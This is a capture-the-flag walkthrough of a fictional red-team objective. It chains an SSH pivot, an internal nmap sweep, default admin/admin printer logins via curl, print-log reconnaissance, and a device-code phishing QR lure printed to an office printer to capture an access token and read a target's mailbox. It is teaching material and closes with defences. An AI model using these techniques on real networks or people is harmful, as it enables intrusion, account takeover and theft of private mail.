# OBJECTIVE 19 - Prishing #
| | |
|---|---|
| **Difficulty** | ❄️❄️❄️ |
| **Category** | Red team — phishing / printers |
| **Tools** | SSH, `nmap`, `curl`, `qrencode` |
| **Weakness (CWE)** | [CWE-1392 — Default Credentials](https://cwe.mitre.org/data/definitions/1392.html) + device-code phishing · report finding [**NP-19**](PENTEST-REPORT.md#np-19) |


## OBJECTIVE : ##
>Tinsel Upatree in the Grand Gallery has a signed statement of work for an authorized job inside Frost Tower. Hear the briefing, get the team in, and enter the flag from the FrostLink Engineering employee's mailbox in your badge. Tinsel's terminal opens after five completed challenges and the full briefing.

#

## HINTS: ##
<details>
  <summary>Hints provided for Objective 19</summary>

>- nmap through proxychains crawls: a SOCKS proxy can't carry SYN packets, so every probe becomes a full proxied connection. From your attack node, `ssh -p 2222 user@localhost` lands you on the pivot host inside the network, and its nmap can sweep the whole subnet in seconds.
>- Once you have a foothold, look for devices on the internal network nobody bothers to secure. Their default logins are rarely changed.
>- Printers plus phishing. Kyle Parrish wrote up a real engagement that followed this path, from default printer credentials to print logs to a QR-code device-code phish: [Don't Say It...Prishing?](https://kyleparrish.com/posts/prishing-printer-phishing/)

</details>

#
## Attack chain at a glance
```mermaid
flowchart TD
    A[SSH to attack node] --> B[Pivot to internal host via key]
    B --> C["nmap SYN scan /24 → HP MFPs"]
    C --> D["Printer admin/admin → job log<br/>names jfrostington (FrostLink Eng)"]
    D --> E[Build device-code QR 'prize certificate']
    E --> F[Print to the MFP → victim scans & authorizes]
    F --> G[Capture access token → Graph Explorer]
    G --> H[Read mailbox msg-009 → flag]
```
#

## PROCEDURE ##
 
Open the Prishing node in your badge and sit through Tinsel's briefing; the attack-node terminal unlocks after that plus five completed challenges. The terminal gives you the connection details:
 
```
SSH  ssh -p 2222 attacker@<attack-node-ip>
Password: attacker
```
 
The banner introduces a **SOCKS5 proxy** listening on `localhost:1080`, which routes into the internal network. It also warns that scanning *through* that proxy is painfully slow.
 
Look at what the operators left lying around:
 
```bash
ls -la ~ ; cat ~/artifacts/frostlink-implant.sh
```
 
The implant script documents the real pivot path and hands us the credentials:
 
```
ssh -i ~/.ssh/id_rsa -p 2222 user@localhost
```
 
Two key facts from that line: the internal account is **`user`** (not `attacker`), and it authenticates with the private **key** `~/.ssh/id_rsa`, not a password.
 
---
 
Now, we can use this information to pivot to the inside host:
 
```bash
ssh -i ~/.ssh/id_rsa -p 2222 user@localhost
```
 
This drops us on the **compromised host**, which sits *inside* the `10.10.1.0/24` internal network.
 
**Why pivot at all, instead of scanning through the proxy?** A SOCKS proxy cannot carry raw **SYN packets**. (SYN = "synchronize", the first packet of the TCP (Transmission Control Protocol) three-way handshake that `nmap`'s default fast scan relies on. Through SOCKS, every probe has to complete a full TCP connection, so scanning a /24 (256 addresses) is extremely slow. Running `nmap` *natively from the inside host* lets it use a real SYN scan again — the whole subnet finishes in seconds.
 
```bash
nmap -sS -T4 -p- 10.10.1.0/24 --open
```
 
(`-sS` = SYN scan, `-p-` = all 65,535 ports, `--open` = only show open ports.) It completes in about 10 seconds and reveals nine live hosts. The interesting ones are **four HP (Hewlett-Packard) Multi-Function Printers (MFPs)**:
 
| IP address | Hostname | Department |
|------------|----------|------------|
| 10.10.1.50 | yuleprint-mfp-finance | Finance |
| 10.10.1.51 | sleighbell-mfp-hr | HR (Human Resources) |
| 10.10.1.52 | tinselmark-mfp-it | IT (Information Technology) |
| 10.10.1.53 | peppermint-mfp-legal | Legal |
 
Each exposes port **80** - this is the Embedded Web Server (EWS), i.e. the printer's built-in web admin page,  Each device also exposes port **9100** which is normally used for raw print/JetDirect.
 
 
Fetch a printer's login page and you'll find a plain web form that sends a `username` and `password` to `/login`. These are the "devices nobody secures" — their factory logins are rarely changed. Spray the common defaults and watch for a redirect (HTTP status **302**) instead of the login page re-rendering (status **200**):
 
```bash
curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" \
  -d "username=admin&password=admin" http://10.10.1.50/login
# -> 302 http://10.10.1.50/admin
```
 
**`admin` / `admin`** works. Now grab a session cookie so you can browse the authenticated pages:
 
```bash
curl -s -c /tmp/c50.txt -d "username=admin&password=admin" http://10.10.1.50/login >/dev/null
```
 
(`-c /tmp/c50.txt` saves the session cookie to a file; reuse it with `-b /tmp/c50.txt`.) The admin area exposes four pages: `/admin/logs` (print history), `/admin/settings`, `/admin/network`, and `/admin/direct-print` (upload a PDF to print).
 
 
Next let's have a look at the logs:
 
```bash
curl -s -b /tmp/c50.txt http://10.10.1.50/admin/logs
```
 
The Finance printer's Job Log lists every print job with the submitting user and department, pulled straight from the company directory. One entry is our mark: - **`jfrostington`** — **FrostLink Engineering** — printed `FrostLink_Orbital_Parameters_v6.pdf` and `Satellite_Mesh_Network_Config.pdf`. He is the only *FrostLink Engineering* user in the log, which matches the objective exactly. For good measure, the Settings page leaks the environment:
 
```bash
curl -s -b /tmp/c50.txt http://10.10.1.50/admin/settings
```
 
It shows **SMTP** server `smtp.frosttower.com` and **LDAP** server `ldap.frosttower.com`. So the domain is **frosttower.com**, and the target's address is `jfrostington@frosttower.com`.
 

From the badge's **Services** and **Bookmarks** pages, the engagement provides a ready-made device-code phishing rig:
 
- **Phishing landing page** `:5000` — the QR code destination. `/claim?user=<username>` starts a device-code session and forwards the victim to the real Snowsoft sign-in. `/admin` is the **Session Monitor** showing captured tokens.
- **ntfy-alerts** `:8082/printer-phish` — a live feed of scans, clicks, authorizations and token captures.
- **Snowsoft** (Frost Tower's identity provider, the fictional stand-in for a cloud login tenant): device sign-in `:8081/devicelogin`, Graph API `:8081/v1.0/` (API = Application Programming Interface), and **Graph Explorer** `:8083/explorer` — a browser tool where you paste a token to read that user's mail, files and contacts.
 
<details>
<summary> How Device-Code Phishing Works </summary>
  
> Normally a device with no keyboard (a TV app, a printer) shows you a short code and asks you to type it at a trusted login page to authorize it. The attack abuses that flow: the attacker starts the login, and tricks the victim into authorizing it. When the victim approves, the attacker receives a valid access **token** — no password or MFA secret ever changes hands. Here, the landing page orchestrates everything for us; we just have to deliver the QR code and collect the token.
</details>
 
Back on the compromised host, we create a QR code pointing at the landing page's claim URL (Uniform Resource Locator) for our target, then wrap it in the provided "prize" lure:
 
```bash
qrencode -o /tmp/qr.png \
  "http://<landing-host>:5000/claim?user=jfrostington"
 
python3 /opt/tools/create_certificate.py -t jfrostington -q /tmp/qr.png -o /tmp/certificate.pdf
```
 
`create_certificate.py` produces a convincing "Congratulations jfrostington! Scan to claim your gift card" PDF with the QR embedded. The target username must match the directory name exactly (`jfrostington`).
 

Now submit the PDF to the Finance printer's queue using the admin cookie from Step 4:
 
```bash
curl -s -b /tmp/c50.txt -F "file=@/tmp/certificate.pdf;type=application/pdf" \
  http://10.10.1.50/admin/direct-print
```
 
(`-F` sends the file as a multipart form upload, the same way the browser's "Submit Print Job" button does.) A 200 response means the job is queued — the phish is delivered.
 
---
 
In your browser, open the **Session Monitor**: `http://<landing-host>:5000/admin`.
 
Within a few seconds the simulated jfrostington session walks through its stages: **Created → QR scanned → Authorized → Token captured**. Once it reads **AUTHORIZED**, it shows the granted scopes (**`Mail.Read User.Read Files.Read`**) and the full access token — a **JWT** (JSON Web Token, the encoded string that proves the login). Click **Copy access token** to grab the complete value (the on-screen preview is truncated). The `:8082/printer-phish` feed echoes the same events live if you want confirmation.

<img width="1408" height="567" alt="1797588452350_image" src="https://github.com/user-attachments/assets/be76bf9f-c940-4119-b638-67ff4586a8a7" />



 
Open **Snowsoft Graph Explorer** `http://<landing-host>:8083/explorer`, paste the token, and list the mailbox:
 
```
GET /v1.0/me/messages
```
 
The standout message is from Jack Frost, subject *"EYES ONLY: FrostLink Master Launch Authorization — DO NOT FORWARD"* (`msg-009`). Open its full body:
 
```
GET /v1.0/me/messages/msg-009
```
 
The **Master Launch Authorization Code** inside `body.content` is the flag:
 
> ## 🏁 `HHC26{pr1nt3r_ph1sh1ng_1s_r3al_thr3at}`
 
Enter it in your badge to close the objective.
 
---
 
## LESSONS LEARNED ##
 
- **SOCKS proxies can't carry SYN packets.** Routing `nmap` through a proxy forces slow full-connect scans. Pivoting onto an internal host to scan natively is faster by orders of magnitude — a reconnaissance lesson as much as an attack one.
- **Printers are soft targets with rich data.** MFPs are rarely patched or re-credentialed, so factory `admin`/`admin` logins are common. Their job logs are an intelligence goldmine: real usernames, departments, and document titles taken straight from the directory — ideal for choosing and tailoring a phishing target.
- **Device-code phishing bypasses passwords and MFA.** The victim authorizes a legitimate-looking login; the attacker walks away with a live access token. QR codes on physical lures (a printed certificate) are an effective, low-suspicion delivery vector.
- **Defences:**
  - Change every printer's default credentials; put printer management interfaces on a segmented, access-controlled network.
  - Disable or tightly scope the OAuth (Open Authorization) device-code grant for tenants that don't need it, and apply conditional-access rules (location, device compliance) to it.
  - Alert on device-code sign-ins and on token use from unexpected locations.
  - Train staff that "scan this QR code to claim a reward" is a classic phishing pattern — treat unexpected QR codes exactly like unexpected links.


 #
[<<< Previous Objective (18 - Kubernetes Introduction)](OBJECTIVE%2018%20-%20Kubernetes%20Introduction.md)|.........................................................| [Next Objective (20 - FrostLink Router) >>>](OBJECTIVE%2020%20-%20Frostlink%20Router.md)|
:-|--|-:
